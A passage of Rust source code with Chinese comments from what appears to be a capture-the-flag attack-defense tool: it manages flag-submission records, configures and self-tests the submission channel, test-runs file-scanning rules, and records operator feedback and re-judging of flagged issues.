                        "resp_body": resp_preview, "resp_truncated": resp_truncated,
                    }));
                }
                Err(reason) => {
                    f.attempts += 1;
                    f.last_error = Some(reason.clone());
                    f.updated_ms = now_ms();
                    if f.attempts >= FLAG_ATTEMPTS_CAP {
                        f.state = flag_state::FAILED.to_string();
                        let payload = serde_json::json!({
                            "flag_id": f.flag_id, "target_id": tid,
                            "attempts": f.attempts, "reason": reason,
                        });
                        self.key_event(event_type::FLAG_SUBMIT_FAILED, Some(tid.as_str()), payload);
                    }
                    fail_n += 1;
                    items.push(serde_json::json!({
                        "flag_id": f.flag_id, "state": f.state, "attempts": f.attempts,
                        "error": reason,
                    }));
                }
            }
            FlagStore::save(&p.flags_dir(), &f)?;
        }
        Ok(serde_json::json!({
            "submitted": ok_n, "failed": fail_n, "parked": parked, "items": items, "notes": notes,
        }))
    }

    /// 人工回填（flag_backfill 臂）：把平台裁定写回台账——注释钦定的
    /// 「裁定归平台，accepted/rejected 人工回填」的承接面。状态可改写为
    /// 词表任意档（submitted→pending 拨回重提也是回填场景，见 flag_submit
    /// 注释）；note 留痕（缺席保留原注记）；accepted 清 last_error（成功
    /// 语义不变量：成功提交后清除）。零网络零调度——不受赛后闸（赛后
    /// 整理台账是设计内场景，同 flag_add）。
    pub fn flag_backfill(
        &self,
        flag_id: &str,
        state: &str,
        note: Option<&str>,
    ) -> Result<serde_json::Value, String> {
        self.require_data_dir()?;
        let state = state.trim();
        if !crate::model::flag_state::ALL.contains(&state) {
            return Err(format!(
                "state 必须是台账词表之一（{}）",
                crate::model::flag_state::ALL.join("/")
            ));
        }
        let note = match note {
            Some(n) if !n.trim().is_empty() => Some(Self::check_entry_text("note", n, 256)?),
            _ => None,
        };
        let p = self.require_data_dir()?;
        let (all, _notes) = FlagStore::list(&p.flags_dir());
        let mut f = all
            .into_iter()
            .find(|f| f.flag_id == flag_id)
            .ok_or_else(|| format!("得分物不存在: {flag_id}"))?;
        let from = f.state.clone();
        f.state = state.to_string();
        if state == flag_state::ACCEPTED {
            f.last_error = None;
        }
        if note.is_some() {
            f.note = note;
        }
        f.updated_ms = now_ms();
        FlagStore::save(&p.flags_dir(), &f)?;
        self.key_event(
            event_type::FLAG_BACKFILLED,
            Some(f.target_id.as_str()),
            serde_json::json!({
                "flag_id": f.flag_id, "from": from, "to": state, "note": f.note,
            }),
        );
        Ok(f.project())
    }

    /// 提交通道读取（channel_get 臂）：缺席 = 缺省档（未配置——url 空是
    /// 「未配置」的单一形态）。读面——不受赛后闸。
    pub fn channel_get(&self) -> Result<serde_json::Value, String> {
        let p = self.require_data_dir()?;
        let ch = ChannelStore::load(&p.channel_file())?;
        let mut v = serde_json::to_value(&ch).map_err(|e| format!("通道序列化失败: {e}"))?;
        v["effective_timeout_secs"] = serde_json::json!(ch.effective_timeout_secs());
        v["configured"] = serde_json::json!(!ch.url.trim().is_empty());
        Ok(serde_json::json!({ "channel": v }))
    }

    /// 试提交自检核心（channel_test/channel_set 共用）：金丝雀内容
    /// `GOUCHEN_SELFCHECK_<ts>` 渲染模板真发一单——平台收单 = ok；传输
    /// 失败 = ok=false（注记原因）。试提交不碰 flag 台账（金丝雀不是
    /// 得分物）；凭据取回失败 = ok=false 注记（自检的职责就是暴露通道
    /// 问题，不硬炸）。
    fn channel_selfcheck(&self, ch: &SubmitChannel) -> serde_json::Value {
        let token = if ch.vault_alias.is_empty() {
            None
        } else {
            match crate::vault::host_secret_get(self.host, &ch.vault_alias) {
                Ok(t) => Some(t),
                Err(e) => {
                    return serde_json::json!({
                        "ok": false,
                        "note": e.message(&ch.vault_alias),
                    });
                }
            }
        };
        let canary = format!("GOUCHEN_SELFCHECK_{}", now_ms());
        let url = ch.render_url(&canary, "selfcheck", token.as_deref());
        let body = ch.render_body(&canary, "selfcheck", token.as_deref());
        let body_opt = if body.is_empty() {
            None
        } else {
            Some(body.as_str())
        };
        match http_client::execute(
            &ch.method,
            &url,
            &ch.headers,
            body_opt,
            http_client::CONNECT_TIMEOUT_MS,
            ch.effective_timeout_secs() * 1000,
        ) {
            Ok(resp) => serde_json::json!({
                "ok": true,
                "http_code": resp.code,
                "latency_ms": resp.latency_ms,
                "note": format!("平台收单 HTTP {}（{} ms）——金丝雀非得分物，台账未动", resp.code, resp.latency_ms),
            }),
            Err(e) => serde_json::json!({ "ok": false, "note": e }),
        }
    }

    /// 试提交自检（channel_test 臂）：罩 estop 与赛后闸（真网络动作）；
    /// 自检结论写回通道配置（selfcheck_* 三字段——操作员配置面板消费）。
    pub fn channel_test(&self) -> Result<serde_json::Value, String> {
        self.require_data_dir()?;
        if self.estop.load(Ordering::SeqCst) {
            return Err("急停冻结中——先释放急停再自检".to_string());
        }
        self.ensure_match_live()?;
        let p = self.require_data_dir()?;
        let mut ch = ChannelStore::load(&p.channel_file())?;
        if ch.url.trim().is_empty() {
            return Err("提交通道未配置——先 channel_set 配置提交地址".to_string());
        }
        let report = self.channel_selfcheck(&ch);
        ch.selfcheck_ok = report.get("ok").and_then(|v| v.as_bool());
        ch.selfcheck_at_ms = Some(now_ms());
        ch.selfcheck_note = report
            .get("note")
            .and_then(|v| v.as_str())
            .map(String::from);
        ch.updated_ms = now_ms();
        ChannelStore::save(&p.channel_file(), &ch)?;
        Ok(
            serde_json::json!({ "tested": true, "report": report, "channel": serde_json::to_value(&ch).map_err(|e| format!("通道序列化失败: {e}"))? }),
        )
    }

    /// 提交通道配置（channel_set 臂）：url 空 = 清除配置（回缺省档）；
    /// body_template 与 url 至少一处必须带 {flag} 占位符（否则提交体永远
    /// 不带得分物——配置面 loud 拦，不等到提交现场）；vault 别名强制本
    /// 插件命名空间前缀；timeout 0 = 缺省、帽 {CHANNEL_TIMEOUT_SECS_CAP}。
    /// 配置变更即重置自检史（旧自检结论对新配置不作数）；selfcheck_submit
    /// = 顺手自检（罩 estop/赛后闸——真网络动作）。通道配置写本身不受
    /// 赛后闸（赛前备赛配置通道是设计内场景）。
    #[allow(clippy::too_many_arguments)]
    pub fn channel_set(
        &self,
        url: &str,
        method: Option<&str>,
        headers: BTreeMap<String, String>,
        body_template: &str,
        vault_alias: &str,
        timeout_secs: u64,
        selfcheck_submit: bool,
    ) -> Result<serde_json::Value, String> {
        let p = self.require_data_dir()?;
        let mut ch = ChannelStore::load(&p.channel_file())?;
        let url = url.trim().to_string();
        if !url.is_empty() {
            if !url.starts_with("http://") && !url.starts_with("https://") {
                return Err(format!("url 必须是 http(s) 形态（空 = 清除配置）: {url}"));
            }
            if url.chars().count() > 512 {
                return Err("url 超帽（≤512 字符）".to_string());
            }
            if !url.contains("{flag}") && !body_template.contains("{flag}") {
                return Err(
                    "提交通道必须带 {flag} 占位符（url 或 body_template 至少一处——否则提交体不带得分物）"
                        .to_string(),
                );
            }
        }
        let method = match method {
            Some(m) if !m.trim().is_empty() => http_client::normalize_method(m)?,
            _ => SubmitChannel::default_channel().method,
        };
        if headers.len() > ENTRY_HEADERS_CAP {
            return Err(format!("headers 键数超帽（≤{ENTRY_HEADERS_CAP}）"));
        }
        if body_template.chars().count() > crate::model::CHANNEL_BODY_CHARS_CAP {
            return Err(format!(
                "body_template 超帽（≤{} 字符）",
                crate::model::CHANNEL_BODY_CHARS_CAP
            ));
        }
        let vault_alias = vault_alias.trim().to_string();
        if !vault_alias.is_empty() && !crate::vault::alias_valid(&vault_alias) {
            return Err(format!(
                "vault 别名必须带本插件命名空间前缀 {}",
                crate::vault::ALIAS_PREFIX
            ));
        }
        if timeout_secs > crate::model::CHANNEL_TIMEOUT_SECS_CAP {
            return Err(format!(
                "timeout_secs 超帽（≤{} 秒；0 = 缺省 {} 秒）",
                crate::model::CHANNEL_TIMEOUT_SECS_CAP,
                crate::model::CHANNEL_TIMEOUT_SECS_DEFAULT
            ));
        }
        let url_cleared = url.is_empty();
        ch.url = url;
        ch.method = method;
        ch.headers = headers;
        ch.body_template = body_template.to_string();
        ch.vault_alias = vault_alias;
        ch.timeout_secs = timeout_secs;
        ch.selfcheck_ok = None;
        ch.selfcheck_at_ms = None;
        ch.selfcheck_note = None;
        ch.updated_ms = now_ms();
        ChannelStore::save(&p.channel_file(), &ch)?;
        let mut result = serde_json::json!({
            "saved": true,
            "channel": serde_json::to_value(&ch).map_err(|e| format!("通道序列化失败: {e}"))?,
        });
        if selfcheck_submit {
            if url_cleared {
                // 清配置无可自检——不拿空 url 真发（会往刚清掉的配置上
                // 写一条「url 非法」的失败自检史）。
                result["selfcheck_blocked"] =
                    serde_json::json!("自检未执行（url 空 = 清除配置，无可自检通道）");
            } else if self.estop.load(Ordering::SeqCst) || self.ensure_match_live().is_err() {
                // 自检闸（estop/赛后）罩在网络动作上——配置写已完成，自检被闸
                // 拒时 saved=true + selfcheck_blocked 诚实注记（不吞配置）。
                result["selfcheck_blocked"] = serde_json::json!(
                    "自检未执行（急停冻结或赛后边界——配置已保存，单独 channel_test 补测）"
                );
            } else {
                let report = self.channel_selfcheck(&ch);
                // 自检结论写回（与 channel_test 同一段落账）。
                let mut ch2 = ChannelStore::load(&p.channel_file())?;
                ch2.selfcheck_ok = report.get("ok").and_then(|v| v.as_bool());
                ch2.selfcheck_at_ms = Some(now_ms());
                ch2.selfcheck_note = report
                    .get("note")
                    .and_then(|v| v.as_str())
                    .map(String::from);
                ch2.updated_ms = now_ms();
                ChannelStore::save(&p.channel_file(), &ch2)?;
                result["selfcheck"] = report;
            }
        }
        Ok(result)
    }

    /// 规则试跑（rule_test 臂）：sample 文本过规则集报命中——不落议题不落
    /// 扫描记录（试跑是调参探针不是工作产物）。rules_json 缺席 = 当前合并
    /// 集（默认档案解析——反馈调优后的生效面）；在场 = 单文件草案（同一
    /// 解析器同一校验面——草案过不了 parse 就在试跑现场暴露）。rel 用占位
    /// 名（path_prefix 规则以该名试配——试跑样本无真实路径语境，诚实注记）。
    pub fn rule_test(
        &self,
        rules_json: Option<&str>,
        sample: &str,
    ) -> Result<serde_json::Value, String> {
        if sample.chars().count() > crate::model::RULE_TEST_SAMPLE_CHARS_CAP {
            return Err(format!(
                "sample 超帽（≤{} 字符——试跑样本是片段不是整站镜像）",
                crate::model::RULE_TEST_SAMPLE_CHARS_CAP
            ));
        }
        let rules = match rules_json {
            Some(raw) if !raw.trim().is_empty() => {
                if raw.chars().count() > crate::model::RULE_TEST_DRAFT_CHARS_CAP {
                    return Err(format!(
                        "rules_json 超帽（≤{} 字符）",
                        crate::model::RULE_TEST_DRAFT_CHARS_CAP
                    ));
                }
                let file = parse_rule_file(raw, "rule_test")?;
                merge(&[("rule_test".to_string(), file)])?
            }
            _ => self.attack_web_rules()?,
        };
        let md5 = crate::model::md5_hex(sample.as_bytes());
        let rel = "rule_test/sample.txt";
        let mut hits = Vec::new();
        for c in &rules.compiled {
            if c.hits(rel, &md5, sample) {
                let evidence = c
                    .first_hit_evidence(sample, 80)
                    .map(|(line, snippet)| serde_json::json!({ "line": line, "snippet": snippet }));
                hits.push(serde_json::json!({
                    "rule_id": c.rule.id,
                    "layer": c.rule.layer,
                    "suggestion": c.rule.suggestion,
                    "evidence": evidence,
                }));
            }
        }
        Ok(serde_json::json!({
            "total_rules": rules.compiled.len(),
            "hit_count": hits.len(),
            "hits": hits,
            "sample_md5": md5,
            "source": if rules_json.map(|r| !r.trim().is_empty()).unwrap_or(false) {
                "draft"
            } else {
                "current"
            },
        }))
    }

    /// 规则调优统计（rule_stats 臂）：议题库按 rule_id 聚合命中与操作员
    /// 反馈——误报率/加白率的账面（规则增删改的决策输入）。rule_id 缺席 =
    /// 全部规则（有议题史的全部 + 当前合并集零命中规则的补全）。读面——
    /// 不受赛后闸。
    pub fn rule_stats(&self, rule_id: Option<&str>) -> Result<serde_json::Value, String> {
        fn stat_row(rid: &str, layer_name: &str) -> serde_json::Value {
            serde_json::json!({
                "rule_id": rid, "layer": layer_name,
                "issues": 0u64, "hits_total": 0u64,
                "pending": 0u64, "analyzed": 0u64, "whitelisted": 0u64,
                "false_positive": 0u64, "whitelist_feedback": 0u64, "miss_judged": 0u64,
            })
        }
        let rules = self.attack_web_rules()?;
        let issues = self.with_issues(|s| s.all().iter().map(|i| (*i).clone()).collect::<Vec<_>>());
        let mut rows: BTreeMap<String, serde_json::Value> = BTreeMap::new();
        for c in &rules.compiled {
            rows.entry(c.rule.id.clone())
                .or_insert_with(|| stat_row(&c.rule.id, &c.rule.layer));
        }
        for i in &issues {
            let v = rows
                .entry(i.rule_id.clone())
                .or_insert_with(|| stat_row(&i.rule_id, &i.layer));
            v["issues"] = serde_json::json!(v["issues"].as_u64().unwrap_or(0) + 1);
            v["hits_total"] =
                serde_json::json!(v["hits_total"].as_u64().unwrap_or(0) + i.hit_count);
            match i.status.as_str() {
                issue_status::PENDING => {
                    v["pending"] = serde_json::json!(v["pending"].as_u64().unwrap_or(0) + 1)
                }
                issue_status::ANALYZED => {
                    v["analyzed"] = serde_json::json!(v["analyzed"].as_u64().unwrap_or(0) + 1)
                }
                issue_status::WHITELISTED => {
                    v["whitelisted"] = serde_json::json!(v["whitelisted"].as_u64().unwrap_or(0) + 1)
                }
                _ => {}
            }
            if let Some(fb) = &i.feedback {
                match fb.as_str() {
                    crate::model::feedback_kind::FALSE_POSITIVE => {
                        v["false_positive"] =
                            serde_json::json!(v["false_positive"].as_u64().unwrap_or(0) + 1)
                    }
                    crate::model::feedback_kind::WHITELIST => {
                        v["whitelist_feedback"] =
                            serde_json::json!(v["whitelist_feedback"].as_u64().unwrap_or(0) + 1)
                    }
                    crate::model::feedback_kind::MISS_JUDGED => {
                        v["miss_judged"] =
                            serde_json::json!(v["miss_judged"].as_u64().unwrap_or(0) + 1)
                    }
                    _ => {}
                }
            }
        }
        let mut list: Vec<serde_json::Value> = rows.into_values().collect();
        if let Some(rid) = rule_id {
            list.retain(|v| v["rule_id"] == serde_json::json!(rid));
        }
        Ok(serde_json::json!({
            "rules": list,
            "total_issues": issues.len(),
            "ruleset_fingerprint": rules.fingerprint,
        }))
    }

    // -----------------------------------------------------------------------
    // 工具臂支撑（批次 D：judge_context / 反馈三值 / 重研判）
    // -----------------------------------------------------------------------

    /// 重入与重研判共享语境：引擎配置 + 最近扫描锚定的档案（无扫描史 =
    /// 注册表默认解析）+ 四源规则 + 方向提示词 + 扫描根（无扫描史 = 空根
    /// ——相对路径议题读取会诚实失败）。
    fn judge_context(
        &self,
    ) -> Result<(Profile, MergedRules, String, EngineConfig, String), String> {
        let cfg_dir = self.require_config_dir()?;
        let config = EngineConfig::load(cfg_dir)?;
        let runs = self.scans.load_all()?;
        let last = runs.last();
        let profile_id = last.map(|r| r.profile_id.clone());
        let profile = ProfileRegistry::new(cfg_dir).resolve(profile_id.as_deref())?;
        let rules = self.load_rules(&profile.profile_id, face::ATTACK, direction::WEB)?;
        let prompt = self
            .load_direction_prompt(direction::WEB)?
            .unwrap_or_default();
        Ok((
            profile,
            rules,
            prompt,
            config,
            last.map(|r| r.root.clone()).unwrap_or_default(),
        ))
    }

    /// 攻面 web 规则集（默认档案解析——反馈增量的指纹与证据回查消费）。
    fn attack_web_rules(&self) -> Result<MergedRules, String> {
        let cfg = self.require_config_dir()?;
        let profile = ProfileRegistry::new(cfg).resolve(None)?;
        self.load_rules(&profile.profile_id, face::ATTACK, direction::WEB)
    }

    /// 操作员反馈三值落盘（issue_feedback 臂核心）：
    /// - `false_positive`：记录在案（issue.feedback），不改判定链不加规则；
    /// - `whitelist`：状态 → whitelisted + 白名单规则增量（内容指纹键，
    ///   下轮命中即豁免）；
    /// - `miss_judged`：机械恶意结论追加落盘（verdict 改判——研判史追加
    ///   不抹旧）+ 强信号规则增量（下轮直出），状态 pending → analyzed。
    ///
    /// 同值幂等（不重复落增量）；异值诚实拒绝（反馈一次定案）。批量操作
    /// 无部分提交——预检任一 id 不存在或反馈冲突即整批拒绝。
    pub fn apply_operator_feedback(
        &self,
        ids: &[String],
        kind: &str,
        note: &str,
    ) -> Result<Vec<serde_json::Value>, String> {
        if !crate::model::feedback_kind::ALL.contains(&kind) {
            return Err(format!(
                "未知反馈类型: {kind}（允许 {:?}）",
                crate::model::feedback_kind::ALL
            ));
        }
        // 预检（原子性——不落半批状态）。
        for id in ids {
            let issue = self.with_issues(|s| s.get(id).cloned());
            let Some(issue) = issue else {
                return Err(format!("议题不存在: {id}（批量无部分提交——整批拒绝）"));
            };
            if let Some(prev) = &issue.feedback
                && prev != kind
            {
                return Err(format!(
                    "议题 {id} 已有最终动作反馈（{prev}）——反馈一次定案，不接受改值"
                ));
            }
        }
        // 变更段全程持研判互斥锁（与 drain / 数据集手术同一把）：漏报改判
        // 的机械结论落盘与事件外溢必须与手术互斥——放在锁外的话，结论文件/
        // 事件行可能写进刚换代的树（末尾的在册复核只护得住议题回写那一笔）。
        // 锁序与 drain 一致（judge_mutex → issues），反馈不取扫描闸，无环。
        let _judge = self.judge_mutex.lock();
        let mut results = Vec::new();
        for id in ids {
            let mut issue = self
                .with_issues(|s| s.get(id).cloned())
                .ok_or_else(|| format!("议题不存在: {id}"))?;
            if issue.feedback.as_deref() == Some(kind) {
                // 同值幂等——不重复落规则增量。
                results.push(serde_json::json!({
                    "issue_id": id, "feedback": kind, "status": issue.status, "idempotent": true,
                }));
                continue;
            }
            match kind {
                crate::model::feedback_kind::FALSE_POSITIVE => { /* 判定链不动 */ }
                crate::model::feedback_kind::WHITELIST => {
                    issue.status = crate::model::issue_status::WHITELISTED.to_string();
                    self.append_feedback(true, &issue.content_md5, None, note)?;
                }
                crate::model::feedback_kind::MISS_JUDGED => {
                    // 机械恶意结论（证据尽力回查——文件可读才带，缺席不带）。
                    let rules = self.attack_web_rules()?;
                    let snippet_cap = EngineConfig::load(self.require_config_dir()?)?
                        .judge
                        .evidence_snippet_cap;
                    let root = self
                        .scan_history()
                        .ok()
                        .and_then(|runs| runs.last().map(|r| r.root.clone()))
                        .unwrap_or_default();
                    let content = std::fs::read_to_string(issue_abs_path(&root, &issue.path)).ok();
                    let evidence = content.as_deref().and_then(|c| {
                        rules
                            .compiled
                            .iter()
                            .find(|r| r.rule.id == issue.rule_id)
                            .and_then(|r| r.first_hit_evidence(c, snippet_cap))
                    });
                    let (fields, meta) = crate::judge::strong_direct(
                        &issue.issue_id,
                        &issue.path,
                        &issue.rule_id,
                        evidence.clone(),
                        "probe",
                        &rules.fingerprint,
                        now_ms(),
                    );
                    // 借内存态运行记录承载落盘（scan_id="feedback"——不落盘
                    // 不入 running 闸；apply_conclusion 复用 pending→analyzed
                    // 转移与研判史追加）。
                    let mut scratch = ScanRun::new("feedback", "");
                    scratch.scan_id = "feedback".to_string();
                    self.apply_conclusion(
                        &mut scratch,
                        &Candidate {
                            issue_id: issue.issue_id.clone(),
                            rel: issue.path.clone(),
                            md5: issue.content_md5.clone(),
                            layer: issue.layer.clone(),
                            rule_id: issue.rule_id.clone(),
                            suggestion: "probe".to_string(),
                            evidence,
                            excerpt: String::new(),
                            excerpt_truncated: false,
                        },
                        fields.core,
                        meta,
                    );
                    issue.status = crate::model::issue_status::ANALYZED.to_string();
                    // 强信号增量的建议处置与机械结论同源（probe——面语义
                    // 词表值；规则解析器要求非白名单规则必须带建议）。
                    self.append_feedback(
                        false,
                        &issue.content_md5,
                        Some("probe".to_string()),
                        note,
                    )?;
                }
                other => return Err(format!("未知反馈类型: {other}")),
            }
            issue.feedback = Some(kind.to_string());
            issue.updated_ms = now_ms();
            // 在册复核（纵深防御——TTL sweep 不取研判锁，回收可与反馈并发；
            // 数据集手术已被外层研判锁整体挡在变更段之外）：replace 是插入
            // 语义，议题若在反馈处理途中出册，不复核会把它回写成幽灵。复核
            // 与回写在同一次持锁内完成（无窗口）。
            let still_registered = self.with_issues_mut(|s| {
                if s.get(&issue.issue_id).is_some() {
                    s.replace(issue.clone()).map(|()| true)
                } else {
                    Ok(false)
                }
            })?;
            if !still_registered {
                return Err(format!(
                    "议题 {id} 反馈处理途中已出册（TTL 老化回收或数据集已换代）——议题侧反馈未落，已写的规则增量保留"
                ));
            }
            results.push(serde_json::json!({
                "issue_id": id, "feedback": kind, "status": issue.status, "idempotent": false,
            }));
            // 跨面升格（批次 C）：防守面议题被操作员确认（whitelist /
            // miss_judged——false_positive 是否认不升格）→ 关联同指纹或同
            // 路径的攻击面议题 → 升格台账 + key 事件（审计面）。升格是反馈
            // 的审计副作用：失败不回滚反馈本身（错误随行回传，诚实可见）。
            if issue.face == face::DEFENSE
                && (kind == crate::model::feedback_kind::WHITELIST
                    || kind == crate::model::feedback_kind::MISS_JUDGED)
                && let Some(promote) = self.cross_face_promote(&issue, kind)
                && let Some(obj) = results.last_mut().and_then(|v| v.as_object_mut())
            {
                obj.insert("promoted".to_string(), promote);
            }
        }
        Ok(results)
    }

    /// 跨面升格落账（防守确认 → 攻击面关联）：查找同 content_md5 或同路径
    /// 的攻击面议题 → promote.jsonl 台账行（含复现重推建议）→ DEF_PROMOTE
    /// key 事件。台账/事件写失败 = None（调用方随行注记——反馈不回滚）。
    fn cross_face_promote(&self, defense_issue: &Issue, kind: &str) -> Option<serde_json::Value> {
        let p = self.require_data_dir().ok()?;
        let related: Vec<String> = self.with_issues(|s| {
            s.all()
                .iter()
                .filter(|x| {
                    x.face == face::ATTACK
                        && (x.content_md5 == defense_issue.content_md5
                            || x.path == defense_issue.path)
                })
                .map(|x| x.issue_id.clone())
                .collect()
        });
        let now = now_ms();
        let row = serde_json::json!({
            "ts_ms": now,
            "defense_issue_id": defense_issue.issue_id,
            "source": defense_issue.source,
            "kind": kind,
            "related_attack_ids": related,
            "advice": "复现重推建议：disp_repush（按备份版本写回工作区）",
        });
        crate::engine::defense::append_rotated(
            &p.defense_promote_events_file(),
            &p.defense_promote_events_rotated_file(),
            std::slice::from_ref(&row),
            crate::engine::defense::LISTEN_ROTATE_LINES,
        )
        .ok()?;
        self.key_event(
            event_type::DEF_PROMOTE,
            None,
            serde_json::json!({
                "defense_issue_id": defense_issue.issue_id,
                "kind": kind,
                "related_attack_ids": related,
                "ts_ms": now,
            }),
        );
        Some(row)
    }

    /// 议题重研判（issue_rejudge 臂）：失效该内容 MD5 缓存条目 → 重读文件
    /// 复核指纹（已变 = 诚实拒绝——下轮扫描以新指纹重立议题）→ 单候选
    /// drain（真 LLM 或规则直出）→ 返回新结论与统计。estop 置位时诚实拒绝；
    /// 扫描进行中会阻塞到其研判段让出（judge_mutex 串行）。
    ///
    /// **全程持研判互斥锁**（议题查找 → 缓存失效 → drain → 回读结论）：
    /// 缓存失效是写盘副作用——放在锁外的话，数据集手术恰在「查找议题之后、
    /// 进 drain 之前」完成换代，旧树的缓存索引会被写进刚重建的新树；drain
    /// 后的结论回读也会与整树改名相撞。持锁后手术（同把锁）要么整体先于
    /// 本次重研判（议题查不到 → 诚实拒），要么整体晚于它（结论落在旧树）。
    pub fn rejudge_issue(&self, issue_id: &str) -> Result<serde_json::Value, String> {
        self.require_data_dir()?;
        if self.estop.load(Ordering::SeqCst) {
            return Err("急停冻结中——先释放急停再重研判".to_string());
        }
        // 赛后闸（重研判 = 烧 token 的研判调度——调度自动停罩它）。
        self.ensure_match_live()?;
        let _judge = self.judge_mutex.lock();
        let issue = self
            .with_issues(|s| s.get(issue_id).cloned())
            .ok_or_else(|| format!("议题不存在: {issue_id}"))?;
        let (profile, rules, prompt, config, root) = self.judge_context()?;
        let abs = issue_abs_path(&root, &issue.path);
        let bytes =
            std::fs::read(&abs).map_err(|e| format!("议题文件读取失败 {}: {e}", abs.display()))?;
        let md5 = crate::model::md5_hex(&bytes);
        if md5 != issue.content_md5 {
            return Err(format!(
                "议题文件内容已变（存量指纹 {} ≠ 现读 {md5}）——下轮扫描会以新指纹重立议题，存量议题不重研判",
                issue.content_md5
            ));
        }
        // 先失效缓存（否则 drain 直接命中旧结论，重研判空转）。
        let removed = self.invalidate_cache(&md5)?;
        let content = String::from_utf8_lossy(&bytes).into_owned();
        let candidate = candidate_from_issue(&issue, &rules, &config, &content, md5);
        // 借内存态运行记录承载统计（scan_id="rejudge"——不落盘不入 running 闸）。
        let mut run = ScanRun::new(&profile.profile_id, &root);
        run.scan_id = "rejudge".to_string();
        run.status = crate::model::scan_status::RUNNING.to_string();
        let cancel = std::sync::atomic::AtomicBool::new(false);
        self.judge_drain_locked(
            &mut run,
            &profile,
            &rules,
            &prompt,
            &config,
            vec![candidate],
            &cancel,
        );
        let mut out = serde_json::json!({
            "issue_id": issue_id,
            "cache_invalidated": removed,
            "stats": serde_json::to_value(&run.stats).unwrap_or_default(),
            "notes": run.notes,
        });
        if let Some(rec) = self.analysis_latest(issue_id)? {
            out["analysis"] = serde_json::to_value(rec).map_err(|e| e.to_string())?;
        }
        Ok(out)
    }

    // -----------------------------------------------------------------------
    // 取消与状态投影
    // -----------------------------------------------------------------------

    /// 请求取消扫描（受理即返——worker 在下一个检查点退出）。
    pub fn cancel_scan(&self, scan_id: &str) -> Result<String, String> {
        let slot = self.running.lock();
        match slot.as_ref() {
            Some(rs) if rs.run.scan_id == scan_id => {
                rs.cancel.store(true, Ordering::SeqCst);
                Ok(format!(
                    "取消请求已受理（scan_id={scan_id}）——扫描将在下一检查点停止"
                ))
            }
            Some(rs) => Err(format!(
                "scan_id 不匹配：当前运行中扫描是 {}（请求 {scan_id}）",
                rs.run.scan_id
            )),
            None => Err(format!("无运行中扫描（{scan_id} 不在运行）")),
        }
    }

    /// 单扫描状态投影（running 优先，回落盘上记录）。
    pub fn scan_status(&self, scan_id: &str) -> Result<serde_json::Value, String> {
        if let Some(rs) = self.running.lock().as_ref()
            && rs.run.scan_id == scan_id
        {
            return serde_json::to_value(&rs.run).map_err(|e| e.to_string());
        }
        let all = self.scans.load_all()?;
        all.iter()
            .find(|r| r.scan_id == scan_id)
            .map(|r| serde_json::to_value(r).map_err(|e| e.to_string()))
            .unwrap_or_else(|| Err(format!("扫描记录不存在: {scan_id}")))
    }

    /// 当前运行中扫描（无 = None）。
    pub fn running_snapshot(&self) -> Option<ScanRun> {
        self.running.lock().as_ref().map(|rs| rs.run.clone())
    }

    // -----------------------------------------------------------------------
    // 议题/研判/统计投影（工具臂消费面）
    // -----------------------------------------------------------------------

    pub fn with_issues<R>(&self, f: impl FnOnce(&IssueStore) -> R) -> R {
        f(&self.issues.lock())
    }

    pub fn with_issues_mut<R>(&self, f: impl FnOnce(&mut IssueStore) -> R) -> R {
        f(&mut self.issues.lock())
    }

    pub fn analysis_latest(&self, issue_id: &str) -> Result<Option<AnalysisRecord>, String> {
        self.analyses.latest(issue_id)
    }

    /// 全文研判史读取（issue_get 走 analysis_latest——本 accessor 服务
    /// 审计/导出面，批次二审计导出接线消费）。
    #[allow(dead_code)]
    pub fn analysis_file(
        &self,
        issue_id: &str,
    ) -> Result<Option<crate::model::AnalysisFile>, String> {
        self.analyses.load(issue_id)
    }

    /// 议题反馈的规则增量落盘（issue_feedback 臂消费）。
    pub fn append_feedback(
        &self,
        kind_whitelist: bool,
        md5_hex: &str,
        suggestion: Option<String>,
        note: &str,
    ) -> Result<(), String> {
        let cfg = self.require_config_dir()?;
        let path = cfg
            .join("rules")
            .join(face::ATTACK)
            .join(format!("{}.feedback.json", direction::WEB));
        if let Some(parent) = path.parent() {
            std::fs::create_dir_all(parent).map_err(|e| format!("反馈规则目录创建失败: {e}"))?;
        }
        let rule = feedback_rule(kind_whitelist, md5_hex, suggestion, note);
        append_feedback_rule(&path, rule)
    }

    /// 缓存条目失效（issue_rejudge 前置；返回是否真有条目被删）。
    pub fn invalidate_cache(&self, md5: &str) -> Result<bool, String> {
        let mut cache = self.cache.lock();
        cache.remove(md5)
    }

    /// 今日用量（总览统计卡）。
    pub fn usage_today(&self) -> crate::model::UsageDay {
        self.usage.lock().today()
    }

    /// 结论缓存条目数（总览缓存命中率卡分母）。
    pub fn cache_entries(&self) -> usize {
        self.cache.lock().total_entries()
    }

    /// 最新结论 verdict 分布（总览结论分布卡——每议题取最新一条聚合；
    /// 无结论议题不入表）。
    pub fn verdict_counts(&self) -> BTreeMap<String, u64> {
        let mut m: BTreeMap<String, u64> = BTreeMap::new();
        let ids: Vec<String> = self
            .issues
            .lock()
            .all()
            .iter()
            .map(|i| i.issue_id.clone())
            .collect();
        for id in ids {
            if let Ok(Some(rec)) = self.analyses.latest(&id) {
                *m.entry(rec.fields.core.verdict).or_insert(0) += 1;
            }
        }
        m
    }

    /// 最新结论来源分布（rule / llm / cache——缓存命中率 = cache 占比）。
    pub fn source_counts(&self) -> BTreeMap<String, u64> {
        let mut m: BTreeMap<String, u64> = BTreeMap::new();
        let ids: Vec<String> = self
            .issues
            .lock()
            .all()
            .iter()
            .map(|i| i.issue_id.clone())
            .collect();
        for id in ids {
            if let Ok(Some(rec)) = self.analyses.latest(&id) {
                *m.entry(rec.meta.source).or_insert(0) += 1;
            }
        }
        m
    }

    /// 最近一条扫描记录（总览最近扫描卡；None = 无扫描史）。
    pub fn last_scan_record(&self) -> Option<crate::model::ScanRun> {
        self.scans.load_all().ok().and_then(|v| v.last().cloned())
    }

    /// 装载期注记。
    pub fn notes(&self) -> Vec<String> {
        self.startup_notes.lock().clone()
    }

    /// 全部扫描记录（按 started 升序）。
    pub fn scan_history(&self) -> Result<Vec<ScanRun>, String> {
        self.scans.load_all()
    }

    /// 议题库计数摘要（status 臂投影）。
    pub fn issue_counts(&self) -> BTreeMap<String, u64> {
        let mut m = BTreeMap::new();
        for i in self.issues.lock().all() {
            *m.entry(i.status.clone()).or_insert(0) += 1;
        }
        m
    }

    /// 默认档案的轮次投影（总览轮次卡数据）。
    pub fn round_projection(&self) -> Result<serde_json::Value, String> {
        let cfg = self.require_config_dir()?;
        let profile = ProfileRegistry::new(cfg).resolve(None)?;
        Ok(match &profile.round {
            None => serde_json::json!({ "profile_id": profile.profile_id, "round": null }),
            Some(r) => {
